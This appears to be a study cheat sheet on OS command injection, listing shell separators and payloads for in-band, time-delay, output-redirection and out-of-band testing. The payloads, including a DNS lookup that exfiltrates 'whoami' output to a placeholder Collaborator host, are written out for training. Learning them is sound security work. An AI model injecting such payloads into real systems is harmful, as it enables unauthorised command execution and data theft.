# Command Injection

### **Core Concept (What & Why)**

- **Definition:** Executing arbitrary OS commands on the server because the app passes unsafe user input directly into a system shell.
- **Example:** A URL like `?productID=381` is used in a shell command: `stockreport.pl 381`. If you inject `381 & whoami`, the server runs `stockreport.pl 381 & whoami`.
- **Impact:** Full server compromise.

---

### **🛠️ The Metacharacters (Cheat Sheet)**

**Command Separators (Chain commands together)**

- `&` (Works on Win & Linux) → Runs command 1 in background, then command 2.
- `&&` (Win & Linux) → Runs command 2 **only if** command 1 succeeds.
- `|` (Win & Linux) → Pipes output to command 2.
- `||` (Win & Linux) → Runs command 2 **only if** command 1 fails.
- `;` (Linux only) → Sequential execution.
- `\n` or `%0a` (Linux only) → Newline.

**Inline Execution (Linux only)**

- `command`
- `$(command)`

*💡 **Exam Tip:** If the injection point is inside quotes (e.g., `mail -s "User [input]"`), break out of the quotes first: `" ; whoami ; "`*

---

### **🎯 The 4 Exploitation Scenarios (Lab Mapping)**

**1. In-Band (Simple Case)**

- The output is reflected directly in the HTTP response.
- **Payload:** `& echo test123 &`
- **Why use `&` on both sides?** To separate your command from the rest of the original shell command so it doesn't error out and hide your output.

**2. Blind — Time Delays**

- No output returned. Use this to *confirm* the vulnerability.
- **Payload (Linux):** `& ping -c 10 127.0.0.1 &` (or `sleep 10`)
- **Payload (Windows):** `& ping -n 10 127.0.0.1 &`
- **Result:** The HTTP response takes 10 seconds.

**3. Blind — Output Redirection**

- Write the command output to a file in the web root, then fetch it via HTTP.
- **Payload:** `& whoami > /var/www/images/output.txt &`
- **Action:** Browse to `https://target.com/images/output.txt`.

**4. Blind — Out-of-Band (OAST)**

- Force the server to make a DNS/HTTP request to Burp Collaborator.
- **Detection:** `& nslookup YOUR-COLLABORATOR-SUBDOMAIN &`
- **Exfiltration:** `& nslookup`whoami`.YOUR-COLLABORATOR-SUBDOMAIN &`
- **Result:** Check Collaborator logs for `wwwuser.YOUR-COLLABORATOR-SUBDOMAIN`.
